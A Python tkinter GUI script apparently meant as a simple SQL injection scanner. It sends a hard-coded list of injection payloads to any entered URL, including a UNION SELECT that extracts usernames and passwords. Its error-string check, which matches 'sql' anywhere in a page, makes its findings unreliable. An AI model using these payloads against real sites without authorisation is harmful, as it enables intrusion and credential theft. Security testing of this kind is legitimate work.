import requests
import logging
import tkinter as tk
from tkinter import scrolledtext, messagebox

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

# Common SQL Injection payloads
payloads = [
    "' OR '1'='1",
    "' OR '1'='1' -- ",
    "' OR '1'='1' /* ",
    "' UNION SELECT NULL, username, password FROM users -- ",
    "' OR 'x'='x"
]

def scan_for_sql_injection(url):
    """
    Scans the provided URL for SQL injection vulnerabilities
    using predefined payloads.

    Args:
        url (str): The URL to test for SQL injection.
    """
    results = []

    for payload in payloads:
        test_url = f"{url}{payload}"

        try:
            response = requests.get(test_url, timeout=5)

            # Check for common SQL error indicators
            if (
                "syntax error" in response.text.lower()
                or "mysql" in response.text.lower()
                or "sql" in response.text.lower()
            ):
                result = f"[⚠️] Possible SQL Injection detected using payload: {payload}"
                logging.warning(result)
            else:
                result = f"[✅] No vulnerability detected using payload: {payload}"
                logging.info(result)

            results.append(result)

        except requests.exceptions.Timeout:
            result = f"[⏳] Request timed out for payload: {payload}"
            logging.error(result)
            results.append(result)

        except requests.exceptions.RequestException as e:
            result = f"[❌] Error testing payload {payload}: {e}"
            logging.error(result)
            results.append(result)

    return results

def start_scan():
    url = url_entry.get().strip()

    if not url:
        messagebox.showerror("Input Error", "Please enter a valid URL.")
        return

    results = scan_for_sql_injection(url)

    results_text.delete(1.0, tk.END)
    for result in results:
        results_text.insert(tk.END, result + "\n")

# Create main window
root = tk.Tk()
root.title("SQL Injection Scanner")
root.geometry("550x500")

# URL label and entry
url_label = tk.Label(root, text="Enter Target URL:")
url_label.pack(pady=5)

url_entry = tk.Entry(root, width=60)
url_entry.pack(pady=5)

# Scan button
scan_button = tk.Button(
    root,
    text="Scan for SQL Injection",
    command=start_scan
)
scan_button.pack(pady=10)

# Results area
results_text = scrolledtext.ScrolledText(
    root,
    width=65,
    height=20
)
results_text.pack(pady=5)

# Start GUI loop
root.mainloop()
